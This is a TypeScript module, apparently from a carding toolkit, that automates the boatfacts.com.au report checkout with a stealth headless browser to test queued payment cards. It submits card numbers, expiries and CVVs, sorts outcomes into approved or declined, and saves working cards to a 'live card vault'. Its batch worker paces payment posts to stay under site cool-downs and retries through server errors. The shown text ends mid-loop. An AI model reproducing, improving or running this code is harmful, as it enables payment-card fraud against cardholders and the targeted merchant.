/**
* BoatFacts Checkout — boatfacts.com.au (PPSR boat-history / HIN report) card-check lane.
*
* Recon-confirmed flow:
*   1. Vehicle lookup    →  {base}/Home/PurchaseBoatReport  (HIN search)
*   2. Payment form      →  {base}/Payment/Details/0?hin=...&identificationType=boat
*   3. Form post         →  {base}/Payment/Process  (ASP.NET-style submit)
*   4. Receipt / report  →  success page issues receipt number + report access
*
* Payment-page fields (ASP.NET name-suffixed; selectors use $= suffix matches):
*   Required: Name, Email, PostCode, CardNum, CCV, NameOnCard, AcceptsTerms
*
* Env:
*   BOATFACTS_BASE_URL         Override base URL. Default https://www.boatfacts.com.au
*   BOATFACTS_HIN              Target vessel HIN for the checkout lookup.
*   BOATFACTS_EMAIL            Buyer contact email default on the form.
*   BOATFACTS_POSTCODE          Buyer postcode default on the form.
*   BOATFACTS_CARDS_QUEUE      Card queue path. Defaults to shared bpoint/cards_queue.txt.
*   BOATFACTS_DELAY_MS         Delay between batch checks. Default 2500.
*   BOATFACTS_SITE_COOLDOWN_MS Minimum quiet period between payment POSTs. Default 45000.
*   BOATFACTS_HEADLESS         "false" runs the browser headful. Default headless.
*   BOATFACTS_TIMEOUT_MS       Per-card overall timeout. Default 120000.
*
* HIN generation: uses hin_generator.py (if available) to produce a format-valid HIN
* when BOATFACTS_HIN is unset. See hin_generator.py for the authoritative HIN format.
*/

import 'dotenv/config';
import type { Page } from 'playwright';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath, pathToFileURL } from 'url';
import { execFileSync } from 'child_process';
import { launchStealthBrowser } from './browser.js';
import {
  extractCardFromLine,
  capCardholderName,
  maskPan,
  tryFillFieldInPageOrFrames,
  trySelectOptionInPageOrFrames,
  tryCheckboxInPageOrFrames,
  tryClickInPageOrFrames,
  getPageText,
} from './checkout_helpers.js';
import { classifyCheckoutOutcome, isStillOnPaymentForm } from './seams.js';
import { lookupBin, extractBin } from './bin_lookup.js';

// --- Paths ---
const currentDir = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.resolve(currentDir, '..');
const dataDir = path.join(rootDir, 'data');
const resultsDir = path.join(rootDir, 'results', 'boatfacts');
const screenshotsDir = path.join(rootDir, 'screenshots', 'boatfacts');

const statusFile = path.join(dataDir, 'boatfacts_status.json');
const resultsFile = path.join(resultsDir, 'boatfacts_results.json');
const checkoutLogFile = path.join(dataDir, 'boatfacts_checkout_log.json');

export const BOATFACTS_STATUS_FILE = statusFile;
export const BOATFACTS_RESULTS_FILE = resultsFile;
export const BOATFACTS_CHECKOUT_LOG_FILE = checkoutLogFile;

export const BOATFACTS_TARGET_ID = 'boatfacts';
export const BOATFACTS_TARGET_NAME = 'BOATFACTS';

// --- Config ---
export function boatfactsBaseUrl(): string {
  const raw = process.env.BOATFACTS_BASE_URL || 'https://www.boatfacts.com.au';
  return raw.replace(/\/+$/, '');
}

export function boatfactsHin(): string {
  return (process.env.BOATFACTS_HIN || '').trim();
}

function boatfactsEmail(): string {
  return (process.env.BOATFACTS_EMAIL || 'card.checker@example.com').trim();
}

function boatfactsPostcode(): string {
  return (process.env.BOATFACTS_POSTCODE || '2000').trim();
}

function boatfactsCardsQueuePath(): string {
  const raw = (process.env.BOATFACTS_CARDS_QUEUE || 'bpoint/cards_queue.txt').trim();
  return path.isAbsolute(raw) ? raw : path.join(rootDir, raw);
}

export function boatfactsConfigured(): boolean {
  return !!process.env.BOATFACTS_BASE_URL;
}
function boatfactsHeadless(): boolean {
  return !/^(0|false|no|headful)$/i.test(String(process.env.BOATFACTS_HEADLESS ?? 'true'));
}

function boatfactsDelayMs(): number {
  const raw = parseInt(String(process.env.BOATFACTS_DELAY_MS ?? '2500'), 10);
  return Number.isFinite(raw) && raw >= 0 ? raw : 2500;
}

export function boatfactsTimeoutMs(): number {
  const raw = parseInt(String(process.env.BOATFACTS_TIMEOUT_MS ?? '120000'), 10);
  return Number.isFinite(raw) && raw > 0 ? raw : 120000;
}

export function boatfactsApiTimeoutMs(): number {
  return boatfactsTimeoutMs() + 30_000;
}

/**
 * Site-side cool-down between payment POSTs. Same carsalesNetwork infra as bikefacts:
 * the first POST after a quiet period gets a real gateway verdict; subsequent POSTs
 * within the window return HTTP 500 before the gateway is consulted.
 */
export function boatfactsSiteCooldownMs(): number {
  const raw = parseInt(String(process.env.BOATFACTS_SITE_COOLDOWN_MS ?? '45000'), 10);
  return Number.isFinite(raw) && raw >= 0 ? raw : 45_000;
}

/**
 * Resolve the HIN to use for the boat lookup.
 *
 * Priority:
 *   1. BOATFACTS_HIN env (explicit override)
 *   2. hin_generator.py --generate (subprocess) when the script is available
 *   3. BOATFACTS_FALLBACK_HIN placeholder
 */
export async function resolveBoatfactsHin(): Promise<string> {
  const configured = boatfactsHin();
  if (configured) return configured;

  const hinGenPath = path.resolve(rootDir, 'hin_generator.py');
  if (fs.existsSync(hinGenPath)) {
    try {
      const out = execFileSync('python3', [hinGenPath], {
        timeout: 15_000,
        encoding: 'utf-8',
        stdio: ['ignore', 'pipe', 'pipe'],
      });
      const hin = out.trim();
      // hin_generator.py emits human-readable output (HIN line + MIC/Serial/Date).
      // Extract the first 12-character alphanumeric HIN from the output.
      const match = hin.match(/[A-Z0-9]{12}/);
      if (match && match[0]) {
        log(`HIN generated via hin_generator.py: ${match[0]}`, 'info');
        return match[0];
      }
      log(`hin_generator.py returned unrecognisable output: ${hin.slice(0, 100)}`, 'warning');
    } catch (err: any) {
      log(`hin_generator.py failed: ${err?.message || err}`, 'warning');
    }
  }

  log('Using fallback HIN — no BOATFACTS_HIN configured and hin_generator.py unavailable', 'warning');
  return BOATFACTS_FALLBACK_HIN;
}

/**
 * Format-valid placeholder HIN used when none is configured and hin_generator.py
 * is unavailable. Standard HIN is exactly 12 characters (ISO 3779-compliant):
 * manufacturer code (3) + serial (5) + model year (2) + check digit (1) + reason code (1).
 * This placeholder follows that structure: ABC-0GV9H-0822-X-0.
 */
export const BOATFACTS_FALLBACK_HIN = 'ABC0GV9H0822X0';

// --- URL builders ---
export function boatfactsSearchUrl(): string {
  return `${boatfactsBaseUrl()}/Home/PurchaseBoatReport`;
}

export function buildPaymentDetailsUrl(opts?: { hin?: string }): string {
  const params = new URLSearchParams();
  const hin = (opts?.hin ?? boatfactsHin()).trim();
  if (hin) params.set('hin', hin);
  params.set('identificationType', 'boat');
  return `${boatfactsBaseUrl()}/Payment/Details/0?${params.toString()}`;
}

// --- Types ---
export type BoatfactsOutcome = 'APPROVED' | 'DECLINED' | 'TIMEOUT' | 'ERROR';

export interface NormalizedBoatfactsCard {
  card_number: string;
  expiry_month: string;
  expiry_year: string;
  cvv: string;
  cardholder_name: string;
}

export interface BoatfactsCheckResult {
  success: boolean;
  outcome: BoatfactsOutcome;
  target: string;
  target_name: string;
  card_number: string;
  card_last4: string;
  card_number_masked: string;
  cardholder_name?: string;
  expiry_month?: string;
  expiry_year?: string;
  bin?: string | null;
  bin_info?: any;
  hin?: string;
  details: string;
  timestamp: string;
  transaction_date?: string;
  duration: string;
  screenshot?: string;
  error?: string;
  siteError?: boolean;
}

// --- Logging ---
function log(msg: string, level: 'info' | 'success' | 'error' | 'warning' | 'debug' = 'info') {
  const ts = new Date().toLocaleTimeString();
  const prefix = { info: '\u2139', success: '\u2713', error: '\u2717', warning: '\u26a0', debug: '\u00b7' }[level];
  const line = `[${ts}] [BOATFACTS] ${prefix} ${msg}`;
  console.log(line);
  if (level === 'debug') return;
  try {
    const status = fs.existsSync(statusFile) ? JSON.parse(fs.readFileSync(statusFile, 'utf-8')) : { logs: [] };
    if (!Array.isArray(status.logs)) status.logs = [];
    status.logs.push(line);
    if (status.logs.length > 500) status.logs = status.logs.slice(-500);
    safeWrite(statusFile, status);
  } catch { }
}

function safeWrite(filePath: string, data: any) {
  try {
    const dir = path.dirname(filePath);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
  } catch (e: any) {
    log(`Failed to write ${filePath}: ${e.message}`, 'error');
  }
}

// --- Card normalisation ---
export function normalizeBoatfactsCard(
  cardInput: string | Record<string, any> | null | undefined
): NormalizedBoatfactsCard | null {
  if (!cardInput) return null;

  let pan = '';
  let mm = '';
  let yy = '';
  let cvv = '';
  let holder = '';

  if (typeof cardInput === 'string') {
    const card = extractCardFromLine(cardInput);
    if (card) {
      pan = card.card_number;
      mm = card.expiry_month;
      yy = card.expiry_year;
      cvv = card.cvv;
      holder = card.cardholder_name || '';
    }
  } else {
    const obj: Record<string, any> = cardInput;
    pan = String(obj.card_number ?? obj.pan ?? obj.number ?? obj.cardnumber ?? '').replace(/\D/g, '');
    mm = String(obj.expiry_month ?? obj.mm ?? obj.month ?? '').replace(/\D/g, '');
    yy = String(obj.expiry_year ?? obj.yy ?? obj.year ?? '').replace(/\D/g, '');
    cvv = String(obj.cvv ?? obj.cvc ?? obj.cvn ?? obj.cvv2 ?? '').replace(/\D/g, '');
    holder = String(obj.cardholder_name ?? obj.holder ?? obj.name ?? obj.cardholder ?? '');
  }

  const number = pan.replace(/\D/g, '');
  if (!/^\d{13,19}$/.test(number)) return null;

  if (yy.length === 4) yy = yy.slice(2);
  if (!/^\d{2}$/.test(yy)) return null;

  const month = mm.padStart(2, '0');
  if (!/^(0[1-9]|1[0-2])$/.test(month)) return null;

  return {
    card_number: number,
    expiry_month: month,
    expiry_year: yy,
    cvv,
    cardholder_name: capCardholderName(holder) || 'Card Checker',
  };
}

// --- Outcome mapping ---
export function mapBoatfactsPageOutcome(
  pageText: string,
  submitted: boolean,
  currentUrl: string
): { outcome: BoatfactsOutcome; details: string; siteError?: boolean } {
  const base = classifyCheckoutOutcome(pageText, submitted, currentUrl);
  if (base.status === 'SUCCESS') {
    return { outcome: 'APPROVED', details: base.reason || 'Payment approved — receipt issued' };
  }
  if (base.status === 'FAILED') {
    return { outcome: 'DECLINED', details: base.reason || 'Payment declined' };
  }
  if (base.status === 'NO_PAYMENT_REQUIRED') {
    return { outcome: 'APPROVED', details: 'No payment required — report lane already open' };
  }

  const t = String(pageText || '').toLowerCase();
  if (/\b(500|error)\b/.test(t) && /take me back home|carsalesnetwork|internal server error/.test(t)) {
    return {
      outcome: 'ERROR',
      details: 'boatfacts.com.au server error (HTTP 500) on payment submit — site-side failure, card NOT tested (site outage; re-run when boatfacts.com.au recovers)',
      siteError: true,
    };
  }
  if (!isStillOnPaymentForm(t)) {
    if (/report is being prepared|your report (is )?ready|report has been (sent|emailed)|purchase complete|order (complete|confirmed)/.test(t)) {
      return { outcome: 'APPROVED', details: 'BoatFacts report purchase confirmed' };
    }
    if (/payment was not (successful|completed)|your payment could not be (processed|completed)/.test(t)) {
      return { outcome: 'DECLINED', details: 'BoatFacts payment rejected by gateway' };
    }
  }

  return {
    outcome: submitted ? 'TIMEOUT' : 'ERROR',
    details: base.reason || (submitted ? 'No terminal outcome detected' : 'Submit action was not confirmed'),
  };
}

// --- Vault ---
const deadListFile = path.join(rootDir, 'ppsr', 'input_cards.txt');

async function appendDeadCard(card: NormalizedBoatfactsCard): Promise<boolean> {
  try {
    const line = `${card.card_number}|${card.expiry_month}|${card.expiry_year}|${card.cvv}`;
    if (!fs.existsSync(path.dirname(deadListFile))) fs.mkdirSync(path.dirname(deadListFile), { recursive: true });
    fs.appendFileSync(deadListFile, line + '\n');
    log(`Card ****${card.card_number.slice(-4)} moved to dead list (boatfacts)`, 'warning');
    return true;
  } catch (err: any) {
    log(`Failed to write dead list: ${err.message}`, 'error');
    return false;
  }
}

export function recordLiveCard(card: NormalizedBoatfactsCard) {
  try {
    if (card.card_number.length < 13) return;
    let vault: any[] = [];
    const liveCardVaultFile = path.join(rootDir, 'data', 'live_card_vault.json');
    if (fs.existsSync(liveCardVaultFile)) {
      try { vault = JSON.parse(fs.readFileSync(liveCardVaultFile, 'utf8')); } catch { }
    }
    if (vault.some((c: any) => c.card_number === card.card_number)) return;
    vault.push({
      card_number: card.card_number,
      card_last4: card.card_number.slice(-4),
      expiry_month: card.expiry_month,
      expiry_year: card.expiry_year,
      cvv: card.cvv || '',
      cardholder_name: card.cardholder_name || 'Cardholder',
      source_plate: 'BOATFACTS',
      verified_at: new Date().toISOString(),
      details: 'BoatFacts report purchase — card worked',
    });
    fs.writeFileSync(liveCardVaultFile, JSON.stringify(vault, null, 2));
    log(`Card ****${card.card_number.slice(-4)} saved to live card vault (boatfacts)`, 'success');
  } catch (err: any) {
    log(`Failed to write live card vault: ${err.message}`, 'error');
  }
}

// --- Playwright helpers ---
async function sweepBoatfactsEmptyFields(
  page: Page,
  vals: { name: string; email: string; postcode: string }
): Promise<number> {
  let filled = 0;
  try {
    const inputs = await page.locator(
      'input[type="text"]:visible, input[type="tel"]:visible, input[type="email"]:visible'
    ).all();
    for (const input of inputs) {
      try {
        const existing = await input.inputValue().catch(() => '');
        if (existing) continue;
        const desc = `${await input.getAttribute('id').catch(() => '')} ${await input.getAttribute('name').catch(() => '')} ${await input.getAttribute('placeholder').catch(() => '')}`.toLowerCase();
        if (desc.includes('card') || desc.includes('ccv') || desc.includes('cvv')) continue;
        if (desc.includes('email')) { await input.fill(vals.email); filled++; }
        else if (desc.includes('postcode') || desc.includes('zip')) { await input.fill(vals.postcode); filled++; }
        else if (desc.includes('name')) { await input.fill(vals.name); filled++; }
      } catch { }
    }
  } catch { }
  return filled;
}

// --- Main checkout flow ---
export async function runBoatfactsCheckout(
  cardInput: string | Record<string, any>,
  options: {
    headless?: boolean;
    hin?: string;
    email?: string;
    postcode?: string;
    sharedBrowser?: { page: Page };
    onPayPost?: () => void;
  } = {}
): Promise<BoatfactsCheckResult> {
  const startedAt = Date.now();
  const timeoutMs = boatfactsTimeoutMs();
  const email = options.email ?? boatfactsEmail();
  const postcode = options.postcode ?? boatfactsPostcode();
  const headless = options.headless ?? boatfactsHeadless();
  const card = normalizeBoatfactsCard(cardInput);
  if (!card) {
    return {
      success: false,
      outcome: 'ERROR',
      target: BOATFACTS_TARGET_ID,
      target_name: BOATFACTS_TARGET_NAME,
      card_number: '',
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format — could not extract card number, expiry, or holder.',
      timestamp: new Date().toISOString(),
      transaction_date: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }

  const sharedPageIn = options.sharedBrowser?.page ?? null;
  let screenshotFile = '';
  let page: Page | null = null;

  const finish = (
    outcome: BoatfactsOutcome,
    details: string,
    extra?: Partial<BoatfactsCheckResult>
  ): BoatfactsCheckResult => ({
    success: outcome === 'APPROVED',
    outcome,
    target: BOATFACTS_TARGET_ID,
    target_name: BOATFACTS_TARGET_NAME,
    card_number: card!.card_number,
    card_last4: card!.card_number.slice(-4),
    card_number_masked: maskPan(card!.card_number),
    cardholder_name: card!.cardholder_name,
    expiry_month: card!.expiry_month,
    expiry_year: card!.expiry_year,
    bin: extractBin(card!.card_number) ?? null,
    bin_info: (() => { try { return lookupBin(card!.card_number); } catch { return null; } })(),
    hin: (options.hin ?? boatfactsHin()) || undefined,
    details,
    timestamp: new Date().toISOString(),
    transaction_date: new Date().toISOString(),
    duration: `${((Date.now() - startedAt) / 1000).toFixed(1)}s`,
    ...(screenshotFile ? { screenshot: `/screenshots/boatfacts/${screenshotFile}` } : {}),
    ...(extra?.error ? { error: extra.error } : {}),
    ...extra,
  });

  try {
    if (sharedPageIn) {
      page = sharedPageIn;
    } else {
      const launch = await launchStealthBrowser({ headless });
      page = await launch.context.newPage();
    }

    const shotBase = `boatfacts_${Date.now()}`;
    const takeShot = async (suffix: string): Promise<void> => {
      try {
        if (!fs.existsSync(screenshotsDir)) fs.mkdirSync(screenshotsDir, { recursive: true });
        screenshotFile = `${shotBase}_${suffix}.png`;
        await page!.screenshot({ path: path.join(screenshotsDir, screenshotFile), fullPage: true });
      } catch { }
    };

    // Step 1 — HIN lookup
    const hin = (options.hin ?? (await resolveBoatfactsHin())).trim();
    log(`Opening search page: ${boatfactsSearchUrl()} (hin=${hin || 'n/a'})`, 'info');
    await page.goto(boatfactsSearchUrl(), { waitUntil: 'domcontentloaded', timeout: 45_000 });
    await page.waitForTimeout(1500);

    // Step 2 — Fill HIN search field
    const searchFilled = await (async (): Promise<boolean> => {
      const hinOk = await tryFillFieldInPageOrFrames(page, [
        '#Hin', 'input[name="Hin"]', 'input[name="HIN"]',
        'input[id*="Hin" i]', 'input[id*="HIN" i]',
        'input[placeholder*="HIN" i]', 'input[placeholder*="hull" i]',
        'input[placeholder*="identification" i]',
      ], hin, 'HIN', 4000);
      if (!hinOk) return false;
      return tryClickInPageOrFrames(page, [
        '#submitForm', 'form[action*="PurchaseBoatReport"] input[type="submit"]',
        'input[type="submit"]',
      ], 'search submit', 6000);
    })();

    await page.waitForLoadState('load', { timeout: 45_000 }).catch(() => { });
    await page.waitForTimeout(1500);
    const pageText1 = await getPageText(page);
    if (!searchFilled || !isStillOnPaymentForm(pageText1.toLowerCase())) {
      await takeShot('vehicle_lookup_failed');
      return finish('ERROR', 'BoatFacts vehicle lookup failed — search form not found or payment page did not load (check HIN)');
    }
    log('Vehicle resolved — payment form loaded', 'success');

    // Step 3 — Fill payment form
    const holder = card.cardholder_name || 'Card Checker';
    await tryFillFieldInPageOrFrames(page, [
      '#Name', 'input[name="Name"]', 'input[id*="FirstName" i]', 'input[name*="FirstName" i]',
    ], holder, 'first name');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="NameOnCard"]', 'input[name*="NameOnCard" i]', '#NameOnCard',
      'input[name$="CardHolder"]', 'input[placeholder*="name on card" i]',
    ], holder, 'name on card');

    const cardType = card.card_number.startsWith('3') ? 'AmericanExpress'
      : card.card_number.startsWith('5') ? 'MasterCard'
        : card.card_number.startsWith('34') || card.card_number.startsWith('37') ? 'AmericanExpress'
          : 'Visa';
    await trySelectOptionInPageOrFrames(page, [
      '#CardType', 'select[name="CardType"]', 'select[name$="CardType"]',
    ], cardType, 'card type', 1500);
    await tryFillFieldInPageOrFrames(page, [
      'input[type="email"]', 'input[name$="Email"]', 'input[name*="Email" i]', '#Email',
    ], email, 'email');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="PostCode"]', 'input[name*="PostCode" i]', 'input[name$="Zip"]',
      'input[placeholder*="postcode" i]', '#PostCode',
    ], postcode, 'postcode');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="CardNum"]', 'input[name*="CardNum" i]', 'input[name$="CardNumber"]',
      'input[autocomplete="cc-number"]', '#CardNum',
    ], card.card_number, 'card number');
    await tryFillFieldInPageOrFrames(page, [
      'input[name$="CCV"]', 'input[name$="CVV"]', 'input[name$="CVC"]', 'input[name*="CCV" i]',
      'input[autocomplete="cc-csc"]', '#CCV',
    ], card.cvv, 'cvv');

    const expiryFilled = await (async (): Promise<boolean> => {
      const combined = [
        'input[name$="Expiry"]', 'input[name*="Expiry" i]', 'input[placeholder*="mm/yy" i]',
        'input[placeholder*="MM/YY" i]', 'input[autocomplete="cc-exp"]',
      ];
      if (await tryFillFieldInPageOrFrames(page, combined, `${card.expiry_month}/${card.expiry_year}`, 'expiry', 1500)) return true;
      const mmOk = await trySelectOptionInPageOrFrames(page, [
        'select[name$="ExpiryMonth"]', 'select[name*="ExpiryMonth" i]', 'select[name$="Month"]',
      ], card.expiry_month, 'expiry month', 1200);
      const yyOk = await trySelectOptionInPageOrFrames(page, [
        'select[name$="ExpiryYear"]', 'select[name*="ExpiryYear" i]', 'select[name$="Year"]',
      ], card.expiry_year, 'expiry year', 1200);
      return mmOk || yyOk;
    })();

    await tryCheckboxInPageOrFrames(page, [
      'input[type="checkbox"][name*="Terms" i]', 'input[type="checkbox"][name*="Accept" i]',
      'input[type="checkbox"][id*="Terms" i]', '#AcceptsTerms',
    ], 'terms', 1500);

    const swept = await sweepBoatfactsEmptyFields(page, { name: holder, email, postcode });
    if (swept > 0) log(`Sweep filled ${swept} additional empty field(s)`, 'info');

    await takeShot('filled');

    if (!expiryFilled) {
      log('Expiry field could not be located — aborting submit', 'warning');
      await takeShot('no_expiry');
      return finish('ERROR', 'Expiry field not found on BoatFacts payment form');
    }

    const submitted = await tryClickInPageOrFrames(page, [
      'input[type="submit"][name*="Process" i]', 'button[type="submit"]',
      'input[type="submit"]', 'button:has-text("Pay")', 'button:has-text("Submit")',
    ], 'submit', 6000);

    if (!submitted) {
      await takeShot('submit_missing');
      return finish('ERROR', 'Submit button not found or disabled on BoatFacts payment form');
    }
    log('Payment form submitted — waiting for outcome…', 'info');
    try { options.onPayPost?.(); } catch { }

    // Step 4 — Poll for outcome
    const deadline = Date.now() + timeoutMs;
    let outcome: BoatfactsOutcome = 'TIMEOUT';
    let details = 'No terminal outcome detected';
    let siteError: boolean | undefined;

    while (Date.now() < deadline) {
      await page.waitForTimeout(2000);
      try { await page.waitForLoadState('load', { timeout: 3000 }); } catch { }
      const pageText = await getPageText(page);
      const currentUrl = page.url();
      const mapped = mapBoatfactsPageOutcome(pageText, true, currentUrl);
      if (mapped.outcome !== 'TIMEOUT') {
        outcome = mapped.outcome;
        details = mapped.details;
        siteError = mapped.siteError;
        break;
      }
      details = mapped.details || details;
      if (!currentUrl.includes('boatfacts')) {
        outcome = 'ERROR';
        details = `Navigated away from BoatFacts: ${currentUrl}`;
        break;
      }
    }

    await takeShot(
      outcome === 'APPROVED' ? 'approved'
        : outcome === 'DECLINED' ? 'declined'
          : outcome === 'ERROR' ? 'error'
            : 'timeout'
    );
    return finish(outcome, details, siteError ? { siteError: true } : undefined);
  } catch (err: any) {
    const errMsg = err?.message || String(err);
    return finish('ERROR', `Checkout crash: ${errMsg}`, { error: errMsg });
  }
}

// --- Single-card API wrapper ---
export async function checkCardWithBoatfacts(
  cardInput: string | Record<string, any>,
  opts: { headless?: boolean; hin?: string; email?: string; postcode?: string } = {}
): Promise<BoatfactsCheckResult> {
  const card = normalizeBoatfactsCard(cardInput);
  if (!card) {
    return {
      success: false,
      outcome: 'ERROR',
      target: BOATFACTS_TARGET_ID,
      target_name: BOATFACTS_TARGET_NAME,
      card_number: '',
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format — could not extract card number, expiry, or holder.',
      timestamp: new Date().toISOString(),
      transaction_date: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }
  const result = await runBoatfactsCheckout(card, opts)!;
  if (result.outcome === 'APPROVED') recordLiveCard(card);
  return result;
}

// --- Batch worker ---
const BOATFACTS_CARDS_QUEUE_FILE = boatfactsCardsQueuePath();

function loadBfCardQueue(): NormalizedBoatfactsCard[] {
  if (!fs.existsSync(BOATFACTS_CARDS_QUEUE_FILE)) return [];
  const pool: NormalizedBoatfactsCard[] = [];
  for (const line of fs.readFileSync(BOATFACTS_CARDS_QUEUE_FILE, 'utf-8').split('\n')) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith('#')) continue;
    const normalized = normalizeBoatfactsCard(trimmed);
    if (normalized) pool.push(normalized);
  }
  log(`Loaded ${pool.length} cards from queue ${BOATFACTS_CARDS_QUEUE_FILE}`, 'info');
  return pool;
}

async function runBfWorker(): Promise<void> {
  log('═══════════════════════════════════════════════════════════', 'info');
  log('BOATFACTS CARD CHECK — PPSR BOAT-HISTORY REPORT (HIN) CHECKOUT (BROWSER)', 'info');
  log(`Base: ${boatfactsBaseUrl()} | Timeout: ${boatfactsTimeoutMs()}ms | Delay: ${boatfactsDelayMs()}ms | Site cool-down: ${Math.round(boatfactsSiteCooldownMs() / 1000)}s`, 'info');
  log(`Email: ${boatfactsEmail()} | Postcode: ${boatfactsPostcode()}`, 'info');
  log('═══════════════════════════════════════════════════════════', 'info');

  const cards = loadBfCardQueue();
  if (cards.length === 0) {
    log('No cards in queue. Load cards via the Cards Queue or BoatFacts module first.', 'error');
    process.exit(1);
  }

  const status: any = {
    is_running: true,
    total: cards.length,
    completed: 0,
    approved: 0,
    declined: 0,
    current: {
      index: 0,
      total: cards.length,
      card: '',
      expiry: '',
      organisation: BOATFACTS_TARGET_NAME,
    },
    results: [],
    logs: [],
    timestamp: new Date().toISOString(),
  };
  status.results = [];
  status.logs = status.logs || [];

  let shuttingDown = false;
  const markStopped = (signal: string) => {
    if (shuttingDown) return;
    shuttingDown = true;
    try {
      log(`Run interrupted (${signal}) — marking status stopped`, 'warning');
      const snap: any = fs.existsSync(BOATFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BOATFACTS_STATUS_FILE, 'utf-8'))
        : {};
      snap.is_running = false;
      snap.current = null;
      snap.timestamp = new Date().toISOString();
      safeWrite(BOATFACTS_STATUS_FILE, snap);
    } catch { }
  };
  process.once('SIGINT', () => { markStopped('SIGINT'); process.exit(130); });
  process.once('SIGTERM', () => { markStopped('SIGTERM'); process.exit(143); });

  const delayMs = boatfactsDelayMs();
  const siteCooldownMs = boatfactsSiteCooldownMs();
  const canaryIntervalMs = Math.max(siteCooldownMs, 120_000);
  let lastPayPostAt = 0;
  const siteQuietWait = async (): Promise<void> => {
    const since = Date.now() - lastPayPostAt;
    if (lastPayPostAt > 0 && since < siteCooldownMs) {
      const wait = siteCooldownMs - since;
      log(`Site cool-down: waiting ${Math.round(wait / 1000)}s since last payment POST before submitting`, 'info');
      await new Promise(r => setTimeout(r, wait));
      if (shuttingDown) return;
    }
    lastPayPostAt = Date.now();
  };
  const opts = {
    headless: boatfactsHeadless(),
    hin: boatfactsHin() || undefined,
    email: boatfactsEmail(),
    postcode: boatfactsPostcode(),
  };
  let approved = 0;
  let declined = 0;
  let timeoutCount = 0;
  const results: BoatfactsCheckResult[] = [];

  let runnerPage: Page | null = null;
  try {
    const runner = await launchStealthBrowser({ headless: boatfactsHeadless() });
    runnerPage = await runner.context.newPage();
    log('Shared runner browser launched — reusing across cards', 'info');
  } catch (err: any) {
    log(`Shared runner browser launch failed (${err?.message || err}) — falling back to per-card launches`, 'warning');
    runnerPage = null;
  }
  const sharedBrowserOpt = (): Record<string, unknown> =>
    runnerPage && !runnerPage.isClosed() ? { sharedBrowser: { page: runnerPage } } : {};

  const RESULTS_TAIL_LIMIT = 200;
  const RESULTS_WRITE_INTERVAL_MS = 10_000;
  let lastResultsFileWriteAt = 0;

  let consecutiveSiteErrors = 0;
  const SITE_ERROR_RESET_MS = 10 * 60_000;
  let lastSiteErrorAt = 0;
  const SITE_ERROR_LIMIT = 4;
  const SITE_RETRY_ATTEMPTS = 2;
  const SITE_RETRY_BASE_WAIT_MS = 5_000;
  const SITE_RETRY_MAX_WAIT_MS = 45_000;
  const SITE_RETRY_TOTAL_CAP_MS = 3 * 60_000;
  const retryWaitMs = (attempt: number): number => {
    const exp = Math.min(SITE_RETRY_BASE_WAIT_MS * Math.pow(2, attempt - 1), SITE_RETRY_MAX_WAIT_MS);
    return Math.round(exp * (1 + Math.random() * 0.25));
  };
  const isSiteError = (r: BoatfactsCheckResult): boolean => r.outcome === 'ERROR' && r.siteError === true;

  const canaryProbe = async (): Promise<boolean> => {
    log(`Circuit breaker open — probing site health every ${Math.round(canaryIntervalMs / 1000)}s (auto-resume on recovery)…`, 'warning');
    while (!shuttingDown) {
      await new Promise(r => setTimeout(r, canaryIntervalMs));
      if (shuttingDown) break;
      log('Canary probe: re-testing payment endpoint…', 'info');
      let probe: BoatfactsCheckResult | undefined;
      try {
        probe = await runBoatfactsCheckout(
          normalizeBoatfactsCard('4111111111111111|01|30|123')!,
          { ...opts, ...sharedBrowserOpt(), headless: boatfactsHeadless(), onPayPost: () => { lastPayPostAt = Date.now(); } }
        );
      } catch (err: any) {
        log(`Canary probe failed: ${err?.message || err}`, 'warning');
      }
      if (probe && !isSiteError(probe)) {
        log(`Site recovered (canary outcome: ${probe.outcome}) — resuming run with remaining ${cards.length - results.length} card(s)`, 'success');
        return true;
      }
      log(`Canary probe: site still returning 500s (next probe in ${Math.round(canaryIntervalMs / 1000)}s)`, 'info');
    }
    return false;
  };

  status.timestamp = new Date().toISOString();
  safeWrite(BOATFACTS_STATUS_FILE, status);

  for (let i = 0; i < cards.length; i++) {
    if (shuttingDown) break;
    const card = cards[i];
    try {
      const statusSnap: any = fs.existsSync(BOATFACTS_STATUS_FILE)
        ? JSON.parse(fs.readFileSync(BOATFACTS_STATUS_FILE, 'utf-8'))
        : {};
      statusSnap.current = {
        index: i + 1,
        total: cards.length,
        card: `•••• ${card.card_number.slice(-4)}`,
        expiry: `${card.expiry_month}/${card.expiry_year}`,
        organisation: BOATFACTS_TARGET_NAME,
      };
      statusSnap.timestamp = new Date().toISOString();
      safeWrite(BOATFACTS_STATUS_FILE, statusSnap);
    } catch { }

    log(`Checking card •••• ${card.card_number.slice(-4)} (${card.expiry_month}/${card.expiry_year}) — ${i + 1}/${cards.length}`, 'info');

    const cardStart = Date.now();
    let result: BoatfactsCheckResult | undefined;
    let retryBudgetUsed = 0;
    let attemptsUsed = 0;
    for (let attempt = 0; attempt <= SITE_RETRY_ATTEMPTS; attempt++) {
      if (attempt > 0) {
        if (shuttingDown) break;
        const wait = Math.max(retryWaitMs(attempt), 5_000);
        retryBudgetUsed += wait;
        if (retryBudgetUsed > SITE_RETRY_TOTAL_CAP_MS) {
          log(`Retry cool-down budget exhausted (${Math.round(retryBudgetUsed / 1000)}s) — giving up on card •••• ${card.card_number.slice(-4)}`, 'warning');
          break;
        }
        log(`Site-side 500 — retry ${attempt}/${SITE_RETRY_ATTEMPTS} for card •••• ${card.card_number.slice(-4)} after ${Math.round(wait / 1000)}s cool-down`, 'warning');
        await new Promise(r => setTimeout(r, wait));
        if (shuttingDown) break;
      }
      await siteQuietWait();
      if (shuttingDown) break;
      result = await runBoatfactsCheckout(card, { ...opts, ...sharedBrowserOpt(), onPayPost: () => { lastPayPostAt = Date.now(); } });
      attemptsUsed++;
      if (!isSiteError(result)) break;
    }
